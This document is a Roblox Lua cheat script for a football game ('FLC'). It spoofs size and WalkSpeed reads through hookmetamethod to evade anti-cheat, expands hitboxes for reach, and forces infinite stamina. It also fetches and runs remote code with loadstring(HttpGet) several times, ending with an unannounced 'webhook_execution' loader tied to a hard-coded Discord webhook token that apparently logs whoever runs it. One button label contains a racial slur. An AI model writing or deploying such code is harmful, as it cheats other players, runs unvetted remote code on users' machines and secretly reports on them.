
local _LocalPlayer = game:GetService('Players').LocalPlayer
local v2 = _LocalPlayer.Character or _LocalPlayer.CharacterAdded:Wait()
local _LeftLeg = v2:WaitForChild('Left Leg')
local _RightLeg = v2:WaitForChild('Right Leg')
local _LeftArm = v2:WaitForChild('Left Arm')
local _RightArm = v2:WaitForChild('Right Arm')
local _Torso = v2:WaitForChild('Torso')
local _Head = v2:WaitForChild('Head')
local _Ball = workspace:WaitForChild('Ball')
local _Size = _LeftLeg.Size
local _Size2 = _RightLeg.Size
local _Size3 = _LeftArm.Size
local _Size4 = _RightArm.Size
local _Size5 = _Torso.Size
local _Size6 = _Head.Size
local _Size7 = _Ball.Size
local u17 = nil

u17 = hookmetamethod(game, '__index', function(p18, p19)
    if not checkcaller() and p19 == 'Size' then
        if p18 == _LeftLeg then
            return _Size
        end
        if p18 == _RightLeg then
            return _Size2
        end
        if p18 == _LeftArm then
            return _Size3
        end
        if p18 == _RightArm then
            return _Size4
        end
        if p18 == _Torso then
            return _Size5
        end
        if p18 == _Head then
            return _Size6
        end
        if p18 == _Ball then
            return _Size7
        end
    end

    return u17(p18, p19)
end)

local _Humanoid = v2:FindFirstChildOfClass('Humanoid')
local _WalkSpeed = _Humanoid.WalkSpeed
local u22 = nil

u22 = hookmetamethod(game, '__index', function(p23, p24)
    if p23 ~= _Humanoid or (p24 ~= 'WalkSpeed' or checkcaller()) then
        return u22(p23, p24)
    else
        return _WalkSpeed
    end
end)

print('Step 2 completed.')

local _LocalPlayer2 = game.Players.LocalPlayer
local _Decal = (_LocalPlayer2.Character or _LocalPlayer2.CharacterAdded:Wait()):WaitForChild('Head'):FindFirstChildOfClass('Decal')

if _Decal then
    _Decal:Destroy()
end

local v27 = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()
local v28 = v27:CreateWindow({
    Name = ' Gaxify Script  | FLC ',
    LoadingTitle = ' flc ',
    LoadingSubtitle = 'Gax',
    ConfigurationSaving = {
        Enabled = false,
        FolderName = nil,
        FileName = 'Example Hub',
    },
    Discord = {
        Enabled = false,
        Invite = 'https://discord.gg/tB27Zucm',
        RememberJoins = true,
    },
    KeySystem = false,
    KeySettings = {
        Title = 'Key | Gaxify Hub',
        Subtitle = 'Key System',
        Note = 'Key In Discord Server',
        FileName = 'YoutubeHubKey1',
        SaveKey = no,
        GrabKeyFromSite = true,
        Key = {
            'https://pastebin.com/raw/JHsF6G3C',
        },
    },
})
local _ReachStuff = v28:CreateTab('Reach Stuff', nil)

_ReachStuff:CreateSection('Main')
v27:Notify({
    Title = 'You executed the Gaxify script',
    Content = 'Best FLC script ',
    Duration = 5,
    Image = 13047715178,
    Actions = {
        Ignore = {
            Name = 'i know nigga',
            Callback = function()
                print('The user tapped Okay!')
            end,
        },
    },
})
_ReachStuff:CreateSlider({
    Name = 'Legs Size',
    Range = {1, 350},
    Increment = 1,
    Suffix = 'Size',
    CurrentValue = 2,
    Callback = function(p30)
        game.Players.LocalPlayer.Character['Right Leg'].Size = Vector3.new(p30, 2, p30)
        game.Players.LocalPlayer.Character['Left Leg'].Size = Vector3.new(p30, 2, p30)
        game.Players.LocalPlayer.Character['Right Leg'].CanCollide = false
        game.Players.LocalPlayer.Character['Left Leg'].CanCollide = false
        game.Players.LocalPlayer.Character['Right Leg'].Massless = true
        game.Players.LocalPlayer.Character['Left Leg'].Massless = true
    end,
})
_ReachStuff:CreateSlider({
    Name = 'Legs Transparency',
    Range = {0, 1},
    Increment = 0.01,
    Suffix = '',
    CurrentValue = 0,
    Callback = function(p31)
        game.Players.LocalPlayer.Character['Left Leg'].Transparency = p31
        game.Players.LocalPlayer.Character['Right Leg'].Transparency = p31
    end,
})
_ReachStuff:CreateSlider({
    Name = 'Arms Size',
    Range = {1, 350},
    Increment = 1,
    Suffix = 'Size',
    CurrentValue = 2,
    Callback = function(p32)
        game.Players.LocalPlayer.Character['Right Arm'].Size = Vector3.new(p32, p32, 1)
        game.Players.LocalPlayer.Character['Left Arm'].Size = Vector3.new(p32, p32, 1)
        game.Players.LocalPlayer.Character['Right Arm'].CanCollide = false
        game.Players.LocalPlayer.Character['Left Arm'].CanCollide = false
        game.Players.LocalPlayer.Character['Right Arm'].Massless = true
        game.Players.LocalPlayer.Character['Left Arm'].Massless = true
    end,
})
_ReachStuff:CreateSlider({
    Name = 'Arms Transparency',
    Range = {0, 1},
    Increment = 0.01,
    Suffix = '',
    CurrentValue = 0,
    Callback = function(p33)
        game.Players.LocalPlayer.Character['Left Arm'].Transparency = p33
        game.Players.LocalPlayer.Character['Right Arm'].Transparency = p33
    end,
})
_ReachStuff:CreateSlider({
    Name = 'Head Size',
    Range = {1, 350},
    Increment = 1,
    Suffix = 'Size',
    CurrentValue = 2,
    Callback = function(p34)
        game.Players.LocalPlayer.Character.Head.Size = Vector3.new(p34, p34, p34)
        game.Players.LocalPlayer.Character.Head.CanCollide = false
        game.Players.LocalPlayer.Character.Head.Massless = true
    end,
})
_ReachStuff:CreateSlider({
    Name = 'Head Trasparency',
    Range = {0, 1},
    Increment = 0.01,
    Suffix = '',
    CurrentValue = 0,
    Callback = function(p35)
        game.Players.LocalPlayer.Character.Head.Transparency = p35
        game.Players.LocalPlayer.Character.Head.Transparency = p35
    end,
})

local _FakeParts = v28:CreateTab('Fake Parts', nil)

_FakeParts:CreateSection('Main')
_FakeParts:CreateButton({
    Name = 'Left Fake Leg',
    Callback = function()
        local _LocalPlayer3 = game:GetService('Players').LocalPlayer
        local _ = _LocalPlayer3.Character['Left Leg']
        local _Part = Instance.new('Part')

        _Part.Name = 'Left Leg'
        _Part.Size = Vector3.new(1, 2, 1)
        _Part.Transparency = 0
        _Part.Parent = _LocalPlayer3.Character

        local _Motor6D = Instance.new('Motor6D')

        _Motor6D.Name = 'SahteSolBacakMotor6D'
        _Motor6D.Part0 = _LocalPlayer3.Character.Torso
        _Motor6D.Part1 = _Part
        _Motor6D.C0 = CFrame.new(-1, -1, 0, 0, 0, -1, 0, 1, 0, 1, 0, 0)
        _Motor6D.C1 = CFrame.new(-0.5, 1, 0, 0, 0, -1, 0, 1, 0, 1, 0, 0)
        _Motor6D.Parent = _LocalPlayer3.Character.Torso
    end,
})
_FakeParts:CreateButton({
    Name = 'Right Fake Leg',
    Callback = function()
        local _LocalPlayer4 = game:GetService('Players').LocalPlayer
        local _ = _LocalPlayer4.Character['Right Leg']
        local _Part2 = Instance.new('Part')

        _Part2.Name = 'Right Leg'
        _Part2.Size = Vector3.new(1, 2, 1)
        _Part2.Transparency = 0
        _Part2.Parent = _LocalPlayer4.Character

        local _Motor6D2 = Instance.new('Motor6D')

        _Motor6D2.Name = 'SahteSa\u{11f}BacakMotor6D'
        _Motor6D2.Part0 = _LocalPlayer4.Character.Torso
        _Motor6D2.Part1 = _Part2
        _Motor6D2.C0 = CFrame.new(1, -1, 0, 0, 0, 1, 0, 1, 0, -1, 0, 0)
        _Motor6D2.C1 = CFrame.new(0.5, 1, 0, 0, 0, 1, 0, 1, 0, -1, 0, 0)
        _Motor6D2.Parent = _LocalPlayer4.Character.Torso
    end,
})
_FakeParts:CreateButton({
    Name = 'Both Fake Arms',
    Callback = function()
        local function u48(p43, p44, p45)
            local _Part3 = Instance.new('Part')

            _Part3.Size = p44.Size
            _Part3.Color = p45
            _Part3.Anchored = false
            _Part3.CanCollide = false
            _Part3.Massless = true
            _Part3.Transparency = 0
            _Part3.Parent = p43

            local _Weld = Instance.new('Weld')

            _Weld.Part0 = p44
            _Weld.Part1 = _Part3
            _Weld.Parent = p44
        end
        local function u49(_)
            return Color3.fromRGB(1, 1, 1)
        end
        local function v54(p50)
            local v51 = p50:FindFirstChild('Right Arm') or p50:FindFirstChild('RightHand')
            local v52 = p50:FindFirstChild('Left Arm') or p50:FindFirstChild('LeftHand')
            local v53 = u49(p50)

            if v51 then
                u48(p50, v51, v53)
            end
            if v52 then
                u48(p50, v52, v53)
            end
        end

        local _LocalPlayer5 = game.Players.LocalPlayer

        v54(_LocalPlayer5.Character or _LocalPlayer5.CharacterAdded:Wait())
    end,
})
_FakeParts:CreateButton({
    Name = 'Fake Head',
    Callback = function()
        local _LocalPlayer6 = game.Players.LocalPlayer
        local v57 = _LocalPlayer6.Character or _LocalPlayer6.CharacterAdded:Wait()
        local _Part4 = Instance.new('Part')

        _Part4.Name = 'FakeHead'
        _Part4.Size = Vector3.new(2, 1, 1)
        _Part4.Color = Color3.new(1, 0.8, 0.6)
        _Part4.Anchored = false
        _Part4.CanCollide = false

        local _SpecialMesh = Instance.new('SpecialMesh', _Part4)

        _SpecialMesh.MeshType = Enum.MeshType.Head
        _SpecialMesh.Scale = Vector3.new(1.25, 1.25, 1.25)

        local _Head2 = v57:WaitForChild('Head')

        _Part4.CFrame = _Head2.CFrame

        local _WeldConstraint = Instance.new('WeldConstraint')

        _WeldConstraint.Part0 = _Head2
        _WeldConstraint.Part1 = _Part4
        _WeldConstraint.Parent = _Head2
        _Part4.Parent = v57
    end,
})

local _Miscellaneous = v28:CreateTab('Miscellaneous', nil)

_Miscellaneous:CreateSection('Main')
_Miscellaneous:CreateButton({
    Name = 'Night Time',
    Callback = function()
        game:GetService('Lighting').TimeOfDay = '1:00:00'
    end,
})
_Miscellaneous:CreateButton({
    Name = 'Infinite Stamina',
    Callback = function()
        local _LocalPlayer7 = game.Players.LocalPlayer
        local _Stamina = (_LocalPlayer7.Character or _LocalPlayer7.CharacterAdded():Wait()):WaitForChild('Stamina')

        local function u65()
            _Stamina.Value = math.huge
        end

        _Stamina.Changed:Connect(function()
            u65()
        end)

        local v66 = getmetatable(_Stamina)

        if not v66 then
            v66 = {}

            setmetatable(_Stamina, v66)
        end

        local ___index = v66.__index

        function v66.__index(p68, p69)
            if p69 == 'Value' then
                return math.huge
            else
                return ___index(p68, p69)
            end
        end

        local ___newindex = v66.__newindex

        function v66.__newindex(p71, p72, p73)
            if p72 ~= 'Value' then
                return ___newindex(p71, p72, p73)
            end
        end

        local _CurrentCamera = workspace.CurrentCamera
        local u75 = _CurrentCamera:FindFirstChild('ColorCorrectionEffect') or Instance.new('ColorCorrectionEffect')

        u75.Parent = _CurrentCamera

        local _LowStamina = game:GetService('ReplicatedStorage').Assets.Sounds.Misc.LowStamina

        _Stamina.Changed:Connect(function()
            local _Value = _Stamina.Value

            if _Value < 50 then
                u75.Saturation = -((50 - _Value) * 0.005)
            else
                u75.Saturation = 0
            end
            if _Value < 35 then
                _LowStamina.Volume = (50 - _Value) * 0.002
                _LowStamina.PlaybackSpeed = 1 + (35 - _Value) * 0.35 / 35
            else
                _LowStamina.Volume = 0
                _LowStamina.PlaybackSpeed = 1
            end
        end)
    end,
})
_Miscellaneous:CreateButton({
    Name = 'Infinite Yield',
    Callback = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source'))()
    end,
})

getgenv().whscript = 'FLC'
getgenv().webhookexecUrl = 'https://discord.com/api/webhooks/1382005350345084959/WHeKGnqnzIX1I28npgb7aw5XTAVZBpvvCoZFRsT0rcmgdR3qJgP7Frvpjf-CRa21nYGB'

loadstring(game:HttpGet('https://raw.githubusercontent.com/venoxhh/universalscripts/main/webhook_execution'))()
